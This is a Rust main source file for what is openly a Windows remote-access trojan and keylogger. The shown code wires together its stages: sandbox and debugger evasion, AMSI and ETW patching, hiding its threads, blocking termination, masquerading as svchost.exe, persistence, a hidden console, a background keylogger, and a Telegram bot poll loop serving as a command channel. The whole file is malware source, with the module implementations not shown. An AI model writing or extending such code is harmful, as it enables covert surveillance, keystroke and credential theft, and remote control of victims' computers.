#![windows_subsystem = "windows"]
// language: Rust 1.78+, file: src/main.rs, target: x86_64-pc-windows-gnu
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    // 1. anti-analysis gate — bail silently on VM/sandbox/debug
    if !core::defense::safe_to_run() {
        return;
    }

    // 2. patch AMSI + ETW + hide threads from debugger
    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
    }

    // 3. process protection — deny PROCESS_TERMINATE + rename to svchost.exe
    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    // 4. persistence — try admin path first, fallback to user-level
    features::persist::setup_persistence();

    // 5. hide console window if any
    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 {
            let _ = ShowWindow(hwnd, SW_HIDE);
        }
    }

    // 6. start keylogger in background
    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl);

    // 7. TG bot poll loop in background thread
    thread::spawn(|| {
        telegram::poll_bot();
    });

    // 8. keep main alive
    loop {
        thread::sleep(Duration::from_secs(60));
    }
}
